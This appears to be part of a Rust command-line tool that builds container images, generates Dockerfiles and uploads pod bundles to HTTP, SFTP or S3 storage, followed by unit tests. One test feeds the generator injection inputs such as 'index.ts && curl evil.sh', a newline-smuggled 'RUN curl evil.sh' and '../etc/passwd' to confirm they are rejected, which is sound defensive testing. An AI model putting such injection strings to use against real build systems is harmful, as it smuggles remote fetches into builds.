        if( Command::new( "podman" ).arg( "--version" ).stdout( Stdio::null() ).stderr( Stdio::null() ).output().is_ok() )
        {
            build_tool = "podman".to_string();
        }
        else if( Command::new( "docker" ).arg( "--version" ).stdout( Stdio::null() ).stderr( Stdio::null() ).output().is_ok() )
        {
            build_tool = "docker".to_string();
        }
    }

    if( build_tool.is_empty() )
    {
        if( no_build )
        {
            println!( "\x1b[33mBypassing local container image compilation (--no-build active).\x1b[0m" );
        }
        else
        {
            println!( "\x1b[33mWarning: Neither podman nor docker commands could be located on host machine.\x1b[0m" );
            println!( "Please build the container manually using:" );
            println!( "  podman build -f {} -t {} {}", dockerfile_path.display(), image, target_dir.display() );
        }
    }
    else
    {
        let mut build_cmd = Command::new( &build_tool );
        build_cmd.arg( "build" );

        if( build_tool == "podman" )
        {
            build_cmd.arg( "--pull=newer" );
        }
        else if( build_tool == "docker" )
        {
            build_cmd.arg( "--pull" );
        }

        build_cmd
            .arg( "-f" )
            .arg( &dockerfile_path )
            .arg( "-t" )
            .arg( &image )
            .arg( "." )
            .current_dir( &target_dir );

        let pull_flag = if build_tool == "podman" { "--pull=newer " } else { "--pull " };
        println!( "Executing: \x1b[90m{} build {}-f \"{}\" -t {} .\x1b[0m in {}", build_tool, pull_flag, dockerfile_path.display(), image, target_dir.display() );

        build_cmd.stdout( Stdio::piped() );
        build_cmd.stderr( Stdio::piped() );

        let output = build_cmd.output();
        let log_path = target_dir.join( "build.log" );

        match output
        {
            Ok( out ) => {
                let stdout_str = String::from_utf8_lossy( &out.stdout ).to_string();
                let stderr_str = String::from_utf8_lossy( &out.stderr ).to_string();

                let combined = format!( "=== STDOUT ===\n{}\n=== STDERR ===\n{}\n", stdout_str, stderr_str );
                let _ = fs::write( &log_path, combined );

                print!( "{}", stdout_str );
                eprint!( "{}", stderr_str );

                if( !out.status.success() )
                {
                    return Err( "Error building container image".to_string() );
                }
            }
            Err( err ) => {
                let _ = fs::write( &log_path, format!( "Failed to execute build command: {}", err ) );
                return Err( format!( "Failed to execute build command: {}", err ) );
            }
        }

        println!( "\x1b[32;1mSuccessfully bundled Aether pod container image!\x1b[0m" );
        println!( "To run the pod using the daemon sandbox, register and execute via the state panel." );
    }

    if let Some( ref target_name ) = upload_target
    {
        let config = match( aether_config )
        {
            Some( c ) => c,
            None => {
                return Err( "No .aether configuration file located. Cannot upload.".to_string() );
            }
        };

        let storage_map = match( config.storage )
        {
            Some( m ) => m,
            None => {
                return Err( "No 'storage' targets defined in .aether config file.".to_string() );
            }
        };

        let target = match( storage_map.get( target_name ))
        {
            Some( t ) => t,
            None => {
                return Err( format!( "Storage target '{}' is not defined in .aether config file.", target_name ));
            }
        };

        if( export_image )
        {
            if( build_tool.is_empty() )
            {
                return Err( "Cannot export image because neither podman nor docker is installed.".to_string() );
            }

            println!( "Exporting container image {} to tarball...", image );
            let image_tar_path = instances_dir.join( "image.tar" );

            let save_status = Command::new( &build_tool )
                .arg( "save" )
                .arg( "-o" )
                .arg( &image_tar_path )
                .arg( &image )
                .status();

            if( save_status.map( |s| !s.success() ).unwrap_or( true ))
            {
                return Err( "Failed to export container image".to_string() );
            }
        }

        let bundle_filename = format!( "{}-pod.tar.gz", instance_id );
        let bundle_path = std::env::temp_dir().join( &bundle_filename );

        let mut instances_dir_parent = instances_dir.clone();
        instances_dir_parent.pop();

        println!( "Creating bundle archive: {}...", bundle_filename );

        let tar_status = Command::new( "tar" )
            .arg( "-czf" )
            .arg( &bundle_path )
            .arg( "-C" )
            .arg( &instances_dir_parent )
            .arg( &instance_id )
            .status();

        if( export_image )
        {
            let _ = fs::remove_file( instances_dir.join( "image.tar" ));
        }

        if( tar_status.map( |s| !s.success() ).unwrap_or( true ))
        {
            return Err( "Failed to compile pod bundle archive".to_string() );
        }

        match( target )
        {
            StorageTarget::Http( http ) => {
                println!( "Uploading bundle via HTTP to {}...", http.url );
                let method = http.method.clone().unwrap_or_else( || "PUT".to_string() );

                let mut curl_cmd = Command::new( "curl" );
                curl_cmd
                    .arg( "-X" )
                    .arg( &method )
                    .arg( "-T" )
                    .arg( &bundle_path );

                if let Some( ref headers ) = http.headers
                {
                    for ( k, v ) in headers
                    {
                        curl_cmd.arg( "-H" ).arg( format!( "{}: {}", k, v ));
                    }
                }

                curl_cmd.arg( &http.url );

                let status = curl_cmd.status();

                if( status.map( |s| !s.success() ).unwrap_or( true ))
                {
                    let _ = fs::remove_file( &bundle_path );

                    return Err( "HTTP upload failed".to_string() );
                }
            }
            StorageTarget::Sftp( sftp ) => {
                let port = sftp.port.unwrap_or( 22 );
                let path = sftp.path.as_deref().unwrap_or( "" ).trim_start_matches( '/' );
                let dest_url = format!( "sftp://{}:{}/{}/{}", sftp.host, port, path, bundle_filename );
                println!( "Uploading bundle via SFTP to {}...", dest_url );

                let mut curl_cmd = Command::new( "curl" );
                curl_cmd
                    .arg( "-T" )
                    .arg( &bundle_path )
                    .arg( &dest_url );

                if let Some( ref password ) = sftp.password
                {
                    curl_cmd.arg( "-u" ).arg( format!( "{}:{}", sftp.username, password ));
                }
                else
                {
                    curl_cmd.arg( "-u" ).arg( &sftp.username );
                }

                let status = curl_cmd.status();

                if( status.map( |s| !s.success() ).unwrap_or( true ))
                {
                    let _ = fs::remove_file( &bundle_path );

                    return Err( "SFTP upload failed".to_string() );
                }
            }
            StorageTarget::S3( s3 ) => {
                println!( "Uploading bundle via S3 to bucket: {}...", s3.bucket );

                let client = S3Client::new(
                    &s3.endpoint,
                    &s3.bucket,
                    &s3.region,
                    &s3.access_key_id,
                    &s3.secret_access_key,
                );

                let url = match( client.presign_put_url( &bundle_filename, std::time::Duration::from_secs( 3600 ) ) )
                {
                    Ok( u ) => u,
                    Err( err ) => {
                        let _ = fs::remove_file( &bundle_path );

                        return Err( format!( "Failed to generate S3 presigned URL: {}", err ) );
                    }
                };

                let mut curl_cmd = Command::new( "curl" );
                curl_cmd
                    .arg( "-X" )
                    .arg( "PUT" )
                    .arg( "-T" )
                    .arg( &bundle_path )
                    .arg( &url );

                let status = curl_cmd.status();

                if( status.map( |s| !s.success() ).unwrap_or( true ))
                {
                    let _ = fs::remove_file( &bundle_path );

                    return Err( "S3 upload failed via curl".to_string() );
                }
            }
        }

        let _ = fs::remove_file( &bundle_path );
        println!( "\x1b[32;1mBundle upload completed successfully!\x1b[0m" );
    }

    Ok( () )
}

fn main()
{
    let args: Vec<String> = env::args().collect();

    if( args.iter().any( |a| a == "-v" || a == "--version" || a == "version" ))
    {
        println!("aether-bundler {}", env!("CARGO_PKG_VERSION"));

        return;
    }

    if( args.iter().any( |a| a == "-h" || a == "--help" ) || args.get( 1 ).map( |s| s.as_str() ) == Some( "help" ))
    {
        let app = build_cli_app();
        if let Some( cmd ) = args.get( 2 ).filter( |_| args.get( 1 ).map( |s| s.as_str() ) == Some( "help" ) )
            && let Some( sub_help ) = app.render_subcommand_help( cmd )
        {
            print!( "{}", sub_help );
            return;
        }
        show_help();

        return;
    }

    if args.get( 1 ).map( |s| s.as_str() ) == Some( "completions" )
    {
        let app = build_cli_app();
        let parsed = app.parse_args( args.iter().skip( 1 ) );
        if let Err( e ) = app.try_handle_standard_command( &parsed )
        {
            eprintln!( "Error: {}", e );
            std::process::exit( 1 );
        }
        return;
    }

    let keep_tmp = args.iter().any( |a| a == "--keep-tmp" );
    let mut temp_dir_to_clean = None;

    let result = run_bundler( &args, &mut temp_dir_to_clean );

    if let Err( err ) = result
    {
        eprintln!( "\x1b[31mBundler Error: {}\x1b[0m", err );

        if( !keep_tmp )
        {
            if let Some( ref path ) = temp_dir_to_clean
            {
                println!( "Cleaning up temporary build folder: {}...", path.display() );
                let _ = fs::remove_dir_all( path );
            }
        }
        else if( temp_dir_to_clean.is_some() )
        {
            println!( "\x1b[33mWarning: Kept temporary build folder: {}\x1b[0m", temp_dir_to_clean.as_ref().unwrap().display() );
        }

        std::process::exit( 1 );
    }

    if( !keep_tmp )
        && let Some( ref path ) = temp_dir_to_clean
        {
            println!( "Cleaning up temporary build folder: {}...", path.display() );
            let _ = fs::remove_dir_all( path );
        }
}

fn validate_dockerfile_relative_path( value: &str, field: &str ) -> Result<(), String>
{
    if value.is_empty()
        || value.starts_with( '/' )
        || value.starts_with( '-' )
        || value.contains( ".." )
        || value.chars().any( |c| {
            !( c.is_ascii_alphanumeric() || c == '_' || c == '.' || c == '/' || c == '-' )
        } )
    {
        return Err( format!( "Invalid {} for Dockerfile generation: '{}'", field, value ) );
    }
    Ok( () )
}

fn sanitize_dockerfile_env_value( value: &str, field: &str ) -> Result<String, String>
{
    if value.chars().any( |c| c.is_control() )
    {
        return Err( format!( "Invalid control character in {} for Dockerfile generation", field ) );
    }
    Ok( value.replace( '\\', "\\\\" ).replace( '"', "\\\"" ).replace( '$', "\\$" ) )
}

fn build_dockerfile_and_default_command(
    runtime_str: &str,
    pkg_name: &str,
    pkg_version: &str,
    main_file: &str,
    build_dir: &str,
    has_build_script: bool,
    is_bun: bool,
) -> Result<(Vec<String>, String), String>
{
    let escaped_name = sanitize_dockerfile_env_value( pkg_name, "package name" )?;
    let escaped_version = sanitize_dockerfile_env_value( pkg_version, "package version" )?;
    validate_dockerfile_relative_path( main_file, "main file" )?;
    validate_dockerfile_relative_path( build_dir, "webBuildDir" )?;

    let env_instructions = format!(
        "ENV npm_package_name=\"{}\"\n\
         ENV npm_package_version=\"{}\"\n",
        escaped_name, escaped_version
    );

    let default_command;
    let dockerfile_content;

    if runtime_str == "web" || runtime_str == "static"
    {
        default_command = vec![
            "busybox".to_string(),
            "httpd".to_string(),
            "-f".to_string(),
            "-p".to_string(),
            "80".to_string(),
            "-h".to_string(),
            "/app".to_string(),
        ];

        if has_build_script
        {
            if is_bun
            {
                dockerfile_content = format!(
                    "FROM oven/bun:alpine AS builder\n\
                    WORKDIR /app\n\
                    COPY package*.json bun.lockb* ./\n\
                    RUN bun install\n\
                    COPY . .\n\
                    RUN bun run build\n\n\
                    FROM flashspys/nginx-static\n\
                    COPY --from=builder /app/{} /static\n",
                    build_dir
                );
            }
            else
            {
                dockerfile_content = format!(
                    "FROM node:alpine AS builder\n\
                    WORKDIR /app\n\
                    COPY package*.json ./\n\
                    RUN npm install\n\
                    COPY . .\n\
                    RUN npm run build\n\n\
                    FROM flashspys/nginx-static\n\
                    COPY --from=builder /app/{} /static\n",
                    build_dir
                );
            }
        }
        else
        {
            dockerfile_content = "FROM flashspys/nginx-static\nCOPY . /static\n".to_string();
        }
    }
    else if runtime_str == "bun"
    {
        default_command = vec![ "bun".to_string(), "run".to_string(), main_file.to_string() ];
        let cmd_json = webergency_stack_core::codec::json::to_string( &default_command );
        dockerfile_content = format!(
            "FROM oven/bun:alpine\n\
            WORKDIR /app\n\
            {}COPY package*.json bun.lockb* ./\n\
            RUN bun install --production\n\
            COPY . .\n\
            CMD {}\n",
            env_instructions, cmd_json
        );
    }
    else if runtime_str == "deno"
    {
        default_command = vec![
            "deno".to_string(),
            "run".to_string(),
            "--allow-net".to_string(),
            main_file.to_string(),
        ];
        let cmd_json = webergency_stack_core::codec::json::to_string( &default_command );
        dockerfile_content = format!(
            "FROM denoland/deno:alpine\n\
            WORKDIR /app\n\
            {}COPY . .\n\
            RUN deno cache {}\n\
            CMD {}\n",
            env_instructions, main_file, cmd_json
        );
    }
    else
    {
        default_command = vec![ "node".to_string(), ".".to_string() ];
        dockerfile_content = format!(
            "FROM node:alpine\n\
            WORKDIR /app\n\
            {}COPY package*.json ./\n\
            RUN npm install --omit=dev\n\
            COPY . .\n\
            CMD [\"node\", \".\"]\n",
            env_instructions
        );
    }

    Ok( ( default_command, dockerfile_content ) )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_dockerfile_generation_rejects_injection_and_escapes_env() {
        assert!(build_dockerfile_and_default_command(
            "deno",
            "app",
            "1.0.0",
            "index.ts && curl evil.sh",
            "dist",
            false,
            false,
        ).is_err());

        assert!(build_dockerfile_and_default_command(
            "web",
            "app",
            "1.0.0",
            "index.js",
            "../etc/passwd",
            true,
            false,
        ).is_err());

        assert!(build_dockerfile_and_default_command(
            "node",
            "app\"\nRUN curl evil.sh",
            "1.0.0",
            "index.js",
            "dist",
            false,
            false,
        ).is_err());

        let (cmd, dockerfile) = build_dockerfile_and_default_command(
            "bun",
            "@scope/my-app",
            "1.0.0",
            "src/index.ts",
            "dist",
            false,
            true,
        ).unwrap();
        assert_eq!(cmd, vec!["bun", "run", "src/index.ts"]);
        assert!(dockerfile.contains("CMD [\"bun\",\"run\",\"src/index.ts\"]"));
    }

    #[test]
    fn test_parse_flat_aether_yaml() {
        let yaml = r#"
id: api-service-node
name: api-service-node
version: 2.0.0
runtime: node
image: aether-api-service-node:latest
allowedDomains:
  - "*.ramp.global"
  - "google.com"
allowedIPs:
  - "8.8.8.8"
ports:
  "8080": api.example.com
  "443": 8443
"#;
        let parsed: ConfigValue = aether_common::system::yaml::from_yaml_str(yaml).unwrap();
        let cfg = parse_container_config_from_manifest(&parsed, "test.yaml").unwrap();
        assert_eq!(cfg.runtime.as_deref(), Some("node"));
        assert_eq!(cfg.image.as_deref(), Some("aether-api-service-node:latest"));
        let domains = cfg.allowed_domains.clone().or(cfg.domains.clone()).unwrap();
        assert!(domains.contains(&"google.com".to_string()));
        let ips = cfg.allowed_ips.clone().or(cfg.ips.clone()).unwrap();
        assert_eq!(ips, vec!["8.8.8.8".to_string()]);
        let ports = cfg.ports.unwrap();
        assert_eq!(ports.get("8080").map(|s| s.as_str()), Some("api.example.com"));
        assert_eq!(ports.get("443").map(|s| s.as_str()), Some("8443"));
    }

    #[test]
    fn test_parse_nested_container_yaml() {
        let yaml = r#"
name: demo
container:
  runtime: bun
  allowedDomains:
    - example.com
"#;
        let parsed: ConfigValue = aether_common::system::yaml::from_yaml_str(yaml).unwrap();
        let cfg = parse_container_config_from_manifest(&parsed, "test.yaml").unwrap();
        assert_eq!(cfg.runtime.as_deref(), Some("bun"));
    }

    #[test]
    fn test_json_value_as_string_ports() {
        assert_eq!(json_value_as_string(&webergency_stack_core::json!(8080)), Some("8080".to_string()));
        assert_eq!(json_value_as_string(&webergency_stack_core::json!("8080")), Some("8080".to_string()));
    }

    #[test]
    fn test_resolve_dockerfile_prefers_aether_docker()
    {
        let dir = std::env::temp_dir().join( format!(
            "aether-docker-resolve-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all( &dir );
        fs::create_dir_all( &dir ).unwrap();
        fs::write( dir.join( "Dockerfile" ), "FROM node:alpine\n" ).unwrap();
        fs::write( dir.join( "aether.docker" ), "FROM python:3.12-slim\n" ).unwrap();

        let resolved = resolve_dockerfile_path( &dir );
        assert_eq!( resolved.file_name().and_then( |n| n.to_str() ), Some( "aether.docker" ));

        let _ = fs::remove_dir_all( &dir );
    }

    #[test]
    fn test_resolve_dockerfile_falls_back_to_dockerfile()
    {
        let dir = std::env::temp_dir().join( format!(
            "aether-docker-fallback-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all( &dir );
        fs::create_dir_all( &dir ).unwrap();

        let resolved = resolve_dockerfile_path( &dir );
        assert_eq!( resolved.file_name().and_then( |n| n.to_str() ), Some( "Dockerfile" ));

        let _ = fs::remove_dir_all( &dir );
    }
}
